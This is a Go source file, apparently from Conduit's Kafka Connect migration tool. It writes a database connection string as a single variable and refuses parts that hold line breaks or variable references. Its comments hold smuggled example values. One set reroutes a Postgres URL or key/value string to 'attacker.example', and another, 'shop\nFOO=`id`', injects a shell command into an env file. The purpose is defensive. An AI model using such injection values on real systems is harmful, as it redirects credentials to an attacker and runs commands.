// Copyright © 2026 Meroxa, Inc.
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package emit

import (
	"fmt"
	"strings"
	"unicode"

	"github.com/conduitio/conduit/pkg/foundation/cerrors"
	"github.com/conduitio/conduit/pkg/kcmigrate"
)

// A connection string (a Postgres url in URL or keyword/value form, a MySQL
// dsn) is never written with a variable inside one of its parts.
//
// Conduit substitutes ${VAR} in a setting at pipeline start (env.ResolveEnv)
// and encodes nothing, so the variable's value becomes connection-string
// syntax. Verified with pgx v5.11.0 (pgconn.ParseConfig, the parser the
// Postgres connector uses) on the strings migrate wrote before this change:
//
//	url postgres://conduit:${PG_PASS}@pg.internal.example:5432/shop
//	PG_PASS=x@attacker.example:5432/shop?  -> host attacker.example, password x
//	url host=pg.internal.example ... password=${PG_PASS} ...
//	PG_PASS=a host=attacker.example        -> host attacker.example, password a
//
// (TestConnectionString_ReferenceCannotReroute reproduces both.) A legitimate
// password with '@', '/', '?', a space or a quote silently became another
// host or another password (invariant 6), and quoting the reference does not
// help: a quote or a backslash in the secret breaks out again.
//
// So when a part would be a variable (a credential, which migrate always
// writes as one, a config-provider reference, or the MySQL tls parameter
// migrate cannot decide), the whole setting is one variable,
// KC_<CONNECTOR>_<SIDE>_<SETTING>: the name the required-settings check gives
// the same setting. The operator writes the full, encoded string; the report
// and secrets.env.template show its shape with a placeholder for each part
// that was a variable, and no value. Conduit's egress policy still vets the
// host, because it runs on the expanded setting (engineSettingsResolver,
// pkg/conduit/hardening.go).

// connString is a connection string some of whose parts are not known to
// migrate.
type connString struct {
	side, setting string
	// key is the pseudo-key the finisher writes the setting as; rule is the
	// finisher name, for the note's Rule.
	key, rule string
	// shape is the string with a {placeholder} for every unknown part. It
	// holds no secret: every secret part is a placeholder.
	shape string
	// encoding says how a value goes into one part of this form.
	encoding string
	// unknown are the unknown parts: the Kafka Connect key (or a description
	// of the part) and the variable migrate would have written for it, ""
	// for a part with no variable (the MySQL tls parameter).
	unknown []connPart
}

type connPart struct {
	key, env string
}

// Encodings of the connection-string forms, for the operator.
const (
	encodingPGURL      = "percent-encode the user and the password (every character except letters, digits and -._~), or a '@', ':', '/', '?' or '#' in them changes the host, the port or the database"
	encodingPGKeyValue = "single-quote every value that has a space, a quote, a backslash or '=' in it and escape ' and \\ inside the quotes with a backslash, or the rest of the value is read as another parameter (host=...)"
	encodingMySQLDSN   = "write the password as it is (go-sql-driver reads it between the first ':' and the last '@' before the last '/'), a user without ':' and a database without '/', and query-escape every parameter value, or a parameter is added or changed (tls=false&...)"
)

// writeConnectionVariable writes cs.setting as one variable, records the
// variable in secrets.env.template with the string's shape, and marks the
// variables of the parts for RetargetConnectionVariables. It returns the
// note that tells the operator what to set.
func (p *Plan) writeConnectionVariable(cs connString) ([]kcmigrate.Note, error) {
	name := strings.Trim(envUnsafe.ReplaceAllString("KC_"+strings.ToUpper(p.ID+"_"+cs.side+"_"+cs.setting), "_"), "_")
	// The same owner as the required-settings variable of the setting, so the
	// setting has one name whichever path writes it.
	env := p.envs.claim(name, p.ID+"\x00required "+cs.side+" "+cs.setting)
	// The shape goes into a secrets.env.template comment and the report: a
	// part that can end a line is refused before anything is written. The
	// required-settings check then makes the setting the variable env (the
	// same owner, so the same name), and the parts' entries point at it.
	if n := p.refuseLineBreakInPart(cs.side, cs.setting, cs.rule, cs.shape); n != nil {
		for _, u := range cs.unknown {
			p.retargetPart(u, env, cs.setting)
		}
		return n, nil
	}
	_, overriddenBy, err := p.Set(cs.side, cs.setting, Ref(env), cs.key)
	switch {
	case isConflict(err) || (err == nil && overriddenBy != ""):
		// A key owns the setting (a refused key claims it, or a higher layer
		// set it): its entry says what happened, and nothing of this string
		// is written.
		return nil, nil
	case err != nil:
		return nil, cerrors.Errorf(cs.rule+": %w", err)
	}
	var keys, sources []string
	literal := false // a part's secret is a literal in the input: the plaintext note must still fire
	for _, u := range cs.unknown {
		keys = append(keys, u.key)
		if u.env == "" {
			continue
		}
		p.retargetPart(u, env, cs.setting)
		for _, s := range p.secrets {
			literal = literal || (s.Env == u.env && s.Literal)
		}
		if src := p.secretSource(u.env); src != "" {
			sources = append(sources, u.key+" "+src)
		}
	}
	origin := fmt.Sprintf("the whole %s of the %s, %s; %s", cs.setting, cs.side, cs.shape, cs.encoding)
	if len(sources) > 0 {
		origin += "; " + strings.Join(sources, ", ")
	}
	p.secrets = append(p.secrets, Secret{Env: env, Connector: p.ID, Key: cs.setting, Origin: origin, Literal: literal})
	return []kcmigrate.Note{{
		Code: kcmigrate.CodeSettingRequired.Reason(), Rule: cs.rule + "/connection-variable",
		Reason: fmt.Sprintf("Parts of the %s's %s are not known to migrate (%s: a secret, a config-provider reference or a value the operator decides), and migrate never puts a variable into one part of a connection string: Conduit substitutes a variable without encoding it, so a value with '@', '/', '?', a space or a quote would change the host or another part. The whole %s is the variable %s.",
			cs.side, cs.setting, strings.Join(keys, ", "), cs.setting, env),
		Fix: fmt.Sprintf("Set %s to the complete %s, %s, with the placeholders filled in; %s (see secrets.env.template).", env, cs.setting, CodeSpan(cs.shape), cs.encoding),
	}}, nil
}

// secretSource says where the value of a part's variable comes from, without
// the value: the config-provider reference, the environment variable Kafka
// Connect read, or the literal in the input.
func (p *Plan) secretSource(env string) string {
	for _, s := range p.secrets {
		if s.Env != env {
			continue
		}
		switch {
		case s.Reference != "":
			return "from " + s.Reference
		case s.Literal:
			return "is a literal in the input"
		default:
			return "from the environment variable " + env
		}
	}
	return ""
}

type retarget struct {
	env, setting string
}

// retargetPart marks the variable of part u for RetargetConnectionVariables:
// its value goes into env, which holds the whole setting.
func (p *Plan) retargetPart(u connPart, env, setting string) {
	if u.env == "" {
		return
	}
	if p.retarget == nil {
		p.retarget = map[string]retarget{}
	}
	p.retarget[u.env] = retarget{env: env, setting: setting}
}

// RetargetConnectionVariables points the entries of the keys whose value went
// into a whole-connection-string variable at that variable. Their own
// variables are not written (Plan.Secrets lists only referenced ones), so an
// entry that named one would send the operator to a variable no pipeline
// reads.
func RetargetConnectionVariables(p *Plan, entryLists ...[]kcmigrate.Entry) {
	for _, list := range entryLists {
		for i := range list {
			e := &list[i]
			if e.Target == nil {
				continue
			}
			r, ok := p.retarget[e.Target.Env]
			if !ok {
				continue
			}
			old := e.Target.Env
			e.Target.Env = r.env
			whole := "the variable " + r.env + ", which holds the whole " + r.setting + " (see secrets.env.template)."
			if populate := "populate " + old + " from it."; strings.Contains(e.Reason, populate) {
				e.Reason = strings.ReplaceAll(e.Reason, populate, "its value goes into "+whole)
				continue
			}
			e.Reason = strings.TrimSpace(e.Reason + " The value goes into " + whole)
		}
	}
}

// refuseVariableInPart is the fail-closed check on a connection string
// composed from literal parts only: the composed Value must hold no variable
// reference. Every part is built with Literal, which writes a '$' of the
// Kafka Connect value as "$$" (Conduit reads it back as '$'), so a reference
// here means a part was built as one (Ref, or file text taken as a Value),
// and Conduit would replace that part with an environment variable's value
// at pipeline start. Such a string is not written; the blocking note says why
// and names the setting's config path. It returns nil when LiteralText reads
// the whole string back as literal text.
func (p *Plan) refuseVariableInPart(side, setting, rule string, composed Value) []kcmigrate.Note {
	if _, ok := LiteralText(composed.String()); ok {
		return nil
	}
	path, err := p.settingPath(side, setting)
	if err != nil {
		path = side + " " + setting
	}
	return []kcmigrate.Note{{
		Code: kcmigrate.CodeKeyUnsupported.Reason(), Blocking: true, Rule: rule + "/variable-in-part",
		Reason: fmt.Sprintf("A part of the %s's %s (%s) is a variable reference, which Conduit replaces with an environment variable's value when the pipeline starts, without encoding it. migrate never puts a variable into one part of a connection string, so the %s is not written.", side, setting, path, setting),
		Fix:    fmt.Sprintf("Set the %s's %s by hand, then re-run.", side, setting),
	}}
}

// refuseUnwritablePart is the fail-closed check on a connection string
// composed from literal parts only, before it is written: no part may end a
// line (refuseLineBreakInPart) or be a variable reference
// (refuseVariableInPart).
func (p *Plan) refuseUnwritablePart(side, setting, rule string, composed Value) []kcmigrate.Note {
	if n := p.refuseLineBreakInPart(side, setting, rule, composed.String()); n != nil {
		return n
	}
	return p.refuseVariableInPart(side, setting, rule, composed)
}

// IsLineBreak reports whether r ends a line for some reader of a
// line-oriented file: a POSIX shell, docker --env-file and systemd split on
// \n, dotenv parsers also on \r, and Python's str.splitlines on \v, \f,
// \x1c-\x1e, U+0085, U+2028 and U+2029. Every control character except tab
// counts, so the set does not depend on which reader the operator uses.
func IsLineBreak(r rune) bool {
	return r != '\t' && unicode.IsControl(r) || r == '\u2028' || r == '\u2029'
}

// refuseLineBreakInPart refuses a connection string with a part that holds a
// line break (IsLineBreak). Such a string's shape, which carries its literal
// parts, goes into a secrets.env.template comment and the report, and a line
// break there would end the comment: the rest of the part becomes a line the
// env file sets or a shell runs ("shop\nFOO=`id`"). No connection string
// needs one, so the string is not written and the blocking note names the
// setting's config path. It returns nil when no part has a line break.
func (p *Plan) refuseLineBreakInPart(side, setting, rule, composed string) []kcmigrate.Note {
	if strings.IndexFunc(composed, IsLineBreak) < 0 {
		return nil
	}
	path, err := p.settingPath(side, setting)
	if err != nil {
		path = side + " " + setting
	}
	return []kcmigrate.Note{{
		Code: kcmigrate.CodeKeyUnsupported.Reason(), Blocking: true, Rule: rule + "/line-break-in-part",
		Reason: fmt.Sprintf("A part of the %s's %s (%s) has a line break or another control character. migrate writes the parts of a connection string into secrets.env.template and the report, where a line break would end the line, so the %s is not written.", side, setting, path, setting),
		Fix:    fmt.Sprintf("Remove the line break from the Kafka Connect value, or set the %s's %s by hand, then re-run.", side, setting),
	}}
}

// CodeSpan returns s as a Markdown code span: the fence is one backtick longer
// than the longest run of backticks in s, so a backtick in s cannot end the
// span early (CommonMark, "Code spans").
func CodeSpan(s string) string {
	longest, run := 0, 0
	for _, r := range s {
		if r != '`' {
			run = 0
			continue
		}
		run++
		longest = max(longest, run)
	}
	fence := strings.Repeat("`", longest+1)
	if longest > 0 {
		return fence + " " + s + " " + fence
	}
	return fence + s + fence
}
